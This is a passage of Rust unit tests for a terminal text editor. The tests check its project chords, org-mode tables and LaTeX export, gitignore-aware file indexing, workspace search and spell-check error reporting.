        assert!(
            app.prompt.is_none(),
            "test-at-point runs immediately, with no confirm prompt"
        );
        let rc = app
            .running_command
            .as_ref()
            .expect("the resolved test command started running");
        assert_eq!(rc.label, "cargo test -- --exact it_works");

        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    #[cfg(feature = "tasks")]
    fn project_subproject_actions_report_no_subproject_outside_any_manifest() {
        let dir = vix_fileops::user_dirs::temp_dir()
            .join(format!("vix-proj-subproj-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(dir.join("src")).unwrap();
        std::fs::write(dir.join("src/main.rs"), "fn main() {}\n").unwrap();
        // No manifest anywhere below `dir`, so no subproject exists.

        let mut app = App::new(dir.clone(), Settings::default());
        app.editor.new_tab_with_content("fn main() {}\n");
        app.editor.active_tab_mut().unwrap().path = Some(dir.join("src/main.rs"));

        app.run_action("project.subproject.compile");
        assert!(app.prompt.is_none());
        assert_eq!(app.status, t!("status.project_no_subproject").to_string());

        app.run_action("project.subproject.find_file");
        assert!(app.palette.is_none());

        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    #[cfg(feature = "tasks")]
    fn emacs_c_p_chords_dispatch_project_actions() {
        let dir = vix_fileops::user_dirs::temp_dir()
            .join(format!("vix-proj-chords-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();

        let mut app = App::new(dir.clone(), Settings::default());
        // `C-c p` arms the third-key prefix instead of dispatching.
        assert!(app.emacs_c_chord_key(KeyEvent::new(KeyCode::Char('p'), KeyModifiers::NONE)));
        assert_eq!(
            app.emacs_chord,
            EmacsChord::CtrlCP,
            "C-c p arms the project family"
        );
        app.emacs_chord = EmacsChord::None;
        // `C-c p c` arms the fourth-key prefix.
        assert!(app.emacs_c_p_chord_key(KeyEvent::new(KeyCode::Char('c'), KeyModifiers::NONE)));
        assert_eq!(
            app.emacs_chord,
            EmacsChord::CtrlCPC,
            "C-c p c arms the command family"
        );
        app.emacs_chord = EmacsChord::None;
        // `C-c p c x` dispatches `project.run_task`; no tasks are defined
        // here, so it reports as much — still proof the chord reached the
        // action rather than falling through to "no chord".
        assert!(app.emacs_c_p_c_chord_key(KeyEvent::new(KeyCode::Char('x'), KeyModifiers::NONE)));
        assert_eq!(app.status, t!("status.no_tasks").to_string());
        // `C-c p c m` arms the fifth-key prefix, and `C-c p c m r` dispatches
        // `project.subproject.run`; no subproject exists here either.
        assert!(app.emacs_c_p_c_chord_key(KeyEvent::new(KeyCode::Char('m'), KeyModifiers::NONE)));
        assert_eq!(
            app.emacs_chord,
            EmacsChord::CtrlCPCM,
            "C-c p c m arms the subproject family"
        );
        app.emacs_chord = EmacsChord::None;
        assert!(app.emacs_c_p_c_m_chord_key(KeyEvent::new(KeyCode::Char('r'), KeyModifiers::NONE)));
        assert_eq!(app.status, t!("status.project_no_subproject").to_string());

        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn org_block_insert_and_latex_export() {
        let scratch = crate::test_scratch::Scratch::new("ws");
        let mut app = App::new(scratch.to_path_buf(), Settings::default());
        app.layout.editor = ratatui::layout::Rect::new(0, 0, 80, 24);
        app.editor.new_tab_with_content("* Title\n");
        app.editor.active_tab_mut().unwrap().editor.set_cursor(8); // end of buffer
        app.run_action("org.block.src");
        let text = app.editor.active_tab().unwrap().text();
        assert!(text.contains("#+begin_src\n\n#+end_src"), "{text:?}");

        app.run_action("org.export_latex");
        let exported = app.editor.active_tab().unwrap().text();
        assert!(exported.contains(r"\section{Title}"), "{exported:?}");
        assert!(exported.contains(r"\begin{document}"));
    }

    #[test]
    fn file_index_honors_gitignore_and_prunes_vendor_dirs() {
        let dir =
            vix_fileops::user_dirs::temp_dir().join(format!("vix-idx-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(dir.join("src")).unwrap();
        std::fs::create_dir_all(dir.join("target")).unwrap();
        std::fs::write(dir.join(".gitignore"), "ignored.txt\n").unwrap();
        std::fs::write(dir.join("src/keep.rs"), "fn main() {}\n").unwrap();
        std::fs::write(dir.join("ignored.txt"), "secret\n").unwrap();
        std::fs::write(dir.join("target/build.out"), "artifact\n").unwrap();

        let mut app = App::new(dir.clone(), Settings::default());
        app.build_file_index();
        let names: Vec<String> = app
            .file_index
            .iter()
            .map(|p| {
                p.strip_prefix(&dir)
                    .unwrap_or(p)
                    .to_string_lossy()
                    .replace('\\', "/")
            })
            .collect();
        assert!(
            names.iter().any(|n| n == "src/keep.rs"),
            "tracked file indexed: {names:?}"
        );
        assert!(
            !names.iter().any(|n| n == "ignored.txt"),
            ".gitignore respected: {names:?}"
        );
        assert!(
            !names.iter().any(|n| n.starts_with("target/")),
            "target pruned: {names:?}"
        );
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn apply_edits_to_text_renames_across_lines() {
        use crate::lsp_core::{Encoding, Position, Range};
        let text = "let foo = 1;\nbar(foo);\n";
        // Replace `foo` on line 0 (cols 4..7) and line 1 (cols 4..7) with `baz`.
        let edit = |line: u32, s: u32, e: u32| {
            (
                Range {
                    start: Position { line, character: s },
                    end: Position { line, character: e },
                },
                "baz".to_string(),
            )
        };
        let out = apply_edits_to_text(text, Encoding::Utf16, &[edit(0, 4, 7), edit(1, 4, 7)]);
        assert_eq!(out, "let baz = 1;\nbar(baz);\n");
    }

    fn buffer_text(terminal: &Terminal<TestBackend>) -> String {
        terminal
            .backend()
            .buffer()
            .content
            .iter()
            .map(ratatui::buffer::Cell::symbol)
            .collect()
    }

    #[test]
    fn renders_workspace_search_panel_with_hits() {
        let dir =
            vix_fileops::user_dirs::temp_dir().join(format!("vix-ps-unit-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(dir.join("note.txt"), "the needle is here\n").unwrap();

        let mut app = App::new(dir.clone(), Settings::default());
        app.run_action("search.workspace");
        for c in "needle".chars() {
            app.on_key(KeyEvent::new(KeyCode::Char(c), KeyModifiers::NONE));
        }
        app.wait_for_workspace_search();
        assert_eq!(app.workspace_search.as_ref().unwrap().hits.len(), 1);

        let mut terminal = Terminal::new(TestBackend::new(100, 40)).unwrap();
        terminal.draw(|f| crate::ui::draw(&mut app, f)).unwrap();
        let text = buffer_text(&terminal);
        assert!(text.contains("Search in Workspace"), "panel title rendered");
        assert!(text.contains("needle"), "the matching line is shown");

        std::fs::remove_dir_all(&dir).ok();
    }

    #[cfg(feature = "image")]
    #[test]
    fn renders_image_tab_without_panic() {
        let scratch = crate::test_scratch::Scratch::new("ws");
        let mut app = App::new(scratch.to_path_buf(), Settings::default());
        // Halfblocks renders into a plain cell buffer — no real terminal needed.
        let picker = ImagePicker::halfblocks();
        let img = image::DynamicImage::new_rgb8(8, 8);
        let proto = picker.new_resize_protocol(img);
        app.editor.open_image(Path::new("/tmp/vix-test.png"), proto);
        assert!(app.editor.active_tab().unwrap().is_image());

        // A full draw of the image tab must not panic.
        let mut terminal = Terminal::new(TestBackend::new(80, 24)).unwrap();
        terminal.draw(|f| crate::ui::draw(&mut app, f)).unwrap();

        // Editing keys are ignored on an image tab.
        app.on_key(KeyEvent::new(KeyCode::Char('x'), KeyModifiers::NONE));
        assert!(!app.editor.active_tab().unwrap().dirty);
    }

    // ----- Org table editor (crates/vix-org-table) -------------------------

    #[test]
    fn org_table_tab_advances_field_and_realigns() {
        let scratch = crate::test_scratch::Scratch::new("ws");
        let mut app = App::new(scratch.to_path_buf(), Settings::default());
        app.layout.editor = ratatui::layout::Rect::new(0, 0, 80, 24);
        app.editor.new_tab_with_content("|a|bb|\n");
        app.editor.active_tab_mut().unwrap().path = Some(PathBuf::from("test.org"));
        App::org_table_set_cursor(app.editor.active_tab_mut().unwrap(), 0, 1); // inside the first field ("a")
        assert!(
            app.org_table_key(KeyEvent::new(KeyCode::Tab, KeyModifiers::NONE)),
            "Tab inside a table field must be intercepted"
        );
        let tab = app.editor.active_tab().unwrap();
        let text = tab.text();
        let line0 = text.lines().next().unwrap();
        assert_ne!(
            line0, "|a|bb|",
            "table realigned (padded) by the Tab: {line0:?}"
        );
        assert!(line0.contains('a') && line0.contains("bb"), "{line0:?}");
        let (line, byte_col) = App::org_table_cursor_pos(tab);
        assert_eq!(line, 0);
        assert_eq!(
            App::org_table_field_index_at(line0, byte_col),
            1,
            "cursor advanced to the second field: {byte_col} in {line0:?}"
        );
    }

    #[test]
    fn org_table_enter_advances_or_creates_a_row() {
        let scratch = crate::test_scratch::Scratch::new("ws");
        let mut app = App::new(scratch.to_path_buf(), Settings::default());
        app.layout.editor = ratatui::layout::Rect::new(0, 0, 80, 24);
        app.editor.new_tab_with_content("| a | b |\n");
        app.editor.active_tab_mut().unwrap().path = Some(PathBuf::from("test.org"));
        App::org_table_set_cursor(app.editor.active_tab_mut().unwrap(), 0, 2); // inside the first field ("a")
        assert!(
            app.org_table_key(KeyEvent::new(KeyCode::Enter, KeyModifiers::NONE)),
            "Enter inside a table field must be intercepted"
        );
        let tab = app.editor.active_tab().unwrap();
        assert_eq!(tab.text().lines().count(), 2, "a fresh row was appended");
        assert_eq!(
            tab.editor.cursor_line(),
            1,
            "cursor followed onto the new row"
        );
    }

    #[test]
    fn org_table_key_does_not_intercept_ordinary_text() {
        let scratch = crate::test_scratch::Scratch::new("ws");
        let mut app = App::new(scratch.to_path_buf(), Settings::default());
        app.layout.editor = ratatui::layout::Rect::new(0, 0, 80, 24);
        app.editor
            .new_tab_with_content("* Heading\nSome ordinary text.\n");
        app.editor.active_tab_mut().unwrap().path = Some(PathBuf::from("test.org"));
        app.editor
            .active_tab_mut()
            .unwrap()
            .editor
            .set_cursor_line(1);
        assert!(
            !app.org_table_key(KeyEvent::new(KeyCode::Tab, KeyModifiers::NONE)),
            "Tab on non-table text must fall through to normal indent behavior"
        );
        assert_eq!(
            app.editor.active_tab().unwrap().text(),
            "* Heading\nSome ordinary text.\n",
            "no-op: nothing was intercepted or rewritten"
        );
    }

    #[test]
    fn org_table_insert_row_above_shifts_the_current_row_down() {
        let scratch = crate::test_scratch::Scratch::new("ws");
        let mut app = App::new(scratch.to_path_buf(), Settings::default());
        app.layout.editor = ratatui::layout::Rect::new(0, 0, 80, 24);
        app.editor.new_tab_with_content("| a | b |\n| c | d |\n");
        app.editor.active_tab_mut().unwrap().path = Some(PathBuf::from("test.org"));
        app.editor
            .active_tab_mut()
            .unwrap()
            .editor
            .set_cursor_line(1); // the "c | d" row
        app.run_action("org.table.insert_row_above");
        let tab = app.editor.active_tab().unwrap();
        let text = tab.text();
        let lines: Vec<&str> = text.lines().collect();
        assert_eq!(lines.len(), 3, "a row was inserted: {lines:?}");
        assert!(lines[0].contains('a') && lines[0].contains('b'));
        assert!(
            !lines[1].contains('c') && !lines[1].contains('d'),
            "the new row is empty: {:?}",
            lines[1]
        );
        assert!(
            lines[2].contains('c') && lines[2].contains('d'),
            "{lines:?}"
        );
        assert_eq!(tab.editor.cursor_line(), 1, "cursor follows the new row");
    }

    #[test]
    fn org_table_sum_column_reports_the_total_on_the_status_line() {
        let scratch = crate::test_scratch::Scratch::new("ws");
        let mut app = App::new(scratch.to_path_buf(), Settings::default());
        app.layout.editor = ratatui::layout::Rect::new(0, 0, 80, 24);
        app.editor.new_tab_with_content("| 1 |\n| 2 |\n| 3 |\n");
        app.editor.active_tab_mut().unwrap().path = Some(PathBuf::from("test.org"));
        app.run_action("org.table.sum_column");
        assert!(
            app.status.contains('6'),
            "status reports the column sum: {:?}",
            app.status
        );
    }

    #[test]
    fn org_table_sort_prompt_opens_and_reorders_rows() {
        let scratch = crate::test_scratch::Scratch::new("ws");
        let mut app = App::new(scratch.to_path_buf(), Settings::default());
        app.layout.editor = ratatui::layout::Rect::new(0, 0, 80, 24);
        app.editor.new_tab_with_content("| 3 |\n| 1 |\n| 2 |\n");
        app.editor.active_tab_mut().unwrap().path = Some(PathBuf::from("test.org"));
        app.run_action("org.table.sort");
        let prompt = app.prompt.take().expect("sort prompt opened");
        assert!(matches!(prompt.kind, PromptKind::OrgTableSort));

        // Sort ascending, numerically, by column 1.
        app.accept_org_table_sort("1 n");
        let text = app.editor.active_tab().unwrap().text();
        assert_eq!(text, "| 1 |\n| 2 |\n| 3 |\n", "{text:?}");
    }

    #[test]
    fn spell_suggest_reports_the_specific_load_error_when_one_occurred() {
        // T541 (Run H): `ensure_speller` used to discard *why* loading the
        // dictionary failed via `.ok()` -- every failure (a permission
        // error, a corrupt dictionary, or simply no dictionary for the
        // locale) looked identical to the user: no feedback at all beyond
        // spell-check quietly not working. `open_spell_suggest` now reports
        // the specific `vix_spellcheck::Error` detail when one was recorded.
        //
        // Set `speller_locale` to the real active locale so `ensure_speller`
        // (called first, unconditionally, by `open_spell_suggest`) sees its
        // own early-return match and skips re-attempting a real dictionary
        // lookup -- this test simulates a prior failure without depending on
        // the untracked `./dictionaries` set or mutating the global i18n
        // locale (both of which the *other* spellcheck tests avoid too, via
        // `#[ignore]`).
        let scratch = crate::test_scratch::Scratch::new("ws");
        let mut app = App::new(scratch.to_path_buf(), Settings::default());
        app.flags.insert(AppFlags::SPELLCHECK);
        app.speller = None;
        app.speller_locale = Some(rust_i18n::locale().to_string());
        app.speller_error = Some("no dictionary found for locale 'xx'".to_string());
        app.open_spell_suggest();
        assert!(
            app.status.contains("no dictionary found for locale 'xx'"),
            "shows the specific load error, not the generic \
             enable-it-and-check-the-directory message: {:?}",
            app.status
        );
    }
}
